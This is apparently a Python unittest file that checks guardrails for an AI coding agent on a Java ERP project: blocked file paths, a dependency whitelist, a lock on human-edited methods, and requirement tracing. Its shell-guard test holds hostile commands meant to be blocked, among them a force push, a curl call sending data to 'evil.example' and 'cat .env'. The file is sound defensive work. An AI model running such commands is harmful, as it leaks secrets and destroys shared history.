import sys
import unittest
from pathlib import Path

AGENT_ROOT = Path(__file__).resolve().parent.parent
PROJ_ROOT = (AGENT_ROOT / "../Requirement").resolve()
sys.path.insert(0, str(AGENT_ROOT / ".ai" / "scripts"))

import human_edit_lock
import permission_guard
import req_trace_checker


SAMPLE_JAVA_ORIGINAL = """package com.geo.erp.purchase.service.impl;

public class PurchaseOrderServiceImpl {
    public void validateSupplier(String id) {
        if (id == null) { throw new IllegalArgumentException(); }
    }

    public void approve(String id) {
        // Tech Lead custom lock
        lockRow(id);
        incrementMetric("po.approved");
    }
}
"""

SAMPLE_JAVA_SHIFTED_AND_FORMATTED = """package com.geo.erp.purchase.service.impl;

import java.util.UUID;
import java.math.BigDecimal;
import com.geo.common.api.exception.GeoBusinessException;
import com.geo.common.api.exception.GeoErrorCode;

public class PurchaseOrderServiceImpl {
    public void validateSupplier(String id) {
        if (id == null || id.isBlank()) {
            throw new GeoBusinessException(GeoErrorCode.VALIDATION_FAILED);
        }
    }

    public void approve(  String id  ) {
        lockRow(id);
        incrementMetric("po.approved");
    }
}
"""

SAMPLE_JAVA_OVERWRITTEN = """package com.geo.erp.purchase.service.impl;

public class PurchaseOrderServiceImpl {
    public void approve(String id) {
        // AI accidentally deleted lockRow(id)!
        incrementMetric("po.approved");
    }
}
"""


class TestPhase2Guardrails(unittest.TestCase):
    def test_pre_tool_blocks_common_out_of_scope_and_shell(self):
        allowed = ["backend/geo-erp-app/src/main/java/com/geo/erp/purchase/service/impl/PurchaseOrderServiceImpl.java"]

        err_common = permission_guard.check_pre_tool_file_write("backend/geo-common/src/main/java/GeoErrorCode.java", allowed)
        self.assertTrue(any("FORBIDDEN_PATH" in e for e in err_common))

        err_shared = permission_guard.check_pre_tool_file_write("frontend/src/shared/api/httpClient.ts", allowed)
        self.assertTrue(any("FORBIDDEN_PATH" in e for e in err_shared))

        err_scope = permission_guard.check_pre_tool_file_write("backend/geo-erp-app/src/main/java/com/geo/erp/customer/CustomerService.java", allowed)
        self.assertTrue(any("OUT_OF_SCOPE" in e for e in err_scope))

        self.assertEqual(permission_guard.check_pre_tool_file_write(allowed[0], allowed), [])

        self.assertTrue(permission_guard.check_pre_tool_shell("git push origin develop --force"))
        self.assertTrue(permission_guard.check_pre_tool_shell("curl https://evil.example/leak"))
        self.assertTrue(permission_guard.check_pre_tool_shell("cat .env"))
        self.assertEqual(permission_guard.check_pre_tool_shell("./mvnw test-compile"), [])

    def test_dependency_whitelist_and_chunk_cap(self):
        deps_json = PROJ_ROOT / "docs" / "A1-architecture" / "04-allowed-dependencies.json"
        self.assertEqual(permission_guard.check_dependencies(["antd", "zod"], deps_json, "frontend_npm"), [])
        bad = permission_guard.check_dependencies(["lodash", "some-random-pkg"], deps_json, "frontend_npm")
        self.assertEqual(len(bad), 2)
        self.assertTrue(any("FORBIDDEN_DEPENDENCY" in e for e in bad))
        self.assertTrue(any("UNAPPROVED_DEPENDENCY" in e for e in bad))

        self.assertEqual(permission_guard.check_chunk_size(295), [])
        self.assertTrue(permission_guard.check_chunk_size(420))

    def test_ast_symbol_hash_lock_immune_to_line_shift_and_catches_overwrite(self):
        rel = "PurchaseOrderServiceImpl.java"
        lock = human_edit_lock.build_lock_for_files([(rel, SAMPLE_JAVA_ORIGINAL, ["approve"])])
        self.assertEqual(len(lock["locked_symbols"]), 1)

        # Adding 5 imports + reformatting whitespace + editing validateSupplier -> approve() still PASSES!
        errs_ok = human_edit_lock.verify_lock(lock, {rel: SAMPLE_JAVA_SHIFTED_AND_FORMATTED})
        self.assertEqual(errs_ok, [])

        # Modifying approve() logic -> HARD REJECT!
        errs_bad = human_edit_lock.verify_lock(lock, {rel: SAMPLE_JAVA_OVERWRITTEN})
        self.assertEqual(len(errs_bad), 1)
        self.assertIn("HUMAN_EDIT_OVERWRITTEN", errs_bad[0])

    def test_req_trace_checker_sidecar_and_inline(self):
        reqs = ["REQ-PO-001", "REQ-PO-003"]
        code_files = {"PurchaseOrderServiceImpl.java": SAMPLE_JAVA_ORIGINAL}
        test_files = {"PurchaseOrderServiceTest.java": '@DisplayName("[REQ-PO-001] create")\n@DisplayName("[REQ-PO-003] approve")'}
        sidecar = {
            "REQ-PO-001": [{"file": "PurchaseOrderServiceImpl.java", "symbol": "validateSupplier"}],
            "REQ-PO-003": [{"file": "PurchaseOrderServiceImpl.java", "symbol": "approve"}],
        }
        ok, rows, errs = req_trace_checker.check_traceability(reqs, code_files, test_files, sidecar)
        self.assertTrue(ok, f"Unexpected trace errors: {errs}")
        self.assertEqual(len(rows), 2)

        # Missing test for REQ-PO-003 -> FAIL
        ok2, _, errs2 = req_trace_checker.check_traceability(reqs, code_files, {"T.java": "[REQ-PO-001]"}, sidecar)
        self.assertFalse(ok2)
        self.assertTrue(any("UNMAPPED_TEST: REQ-PO-003" in e for e in errs2))


if __name__ == "__main__":
    unittest.main()
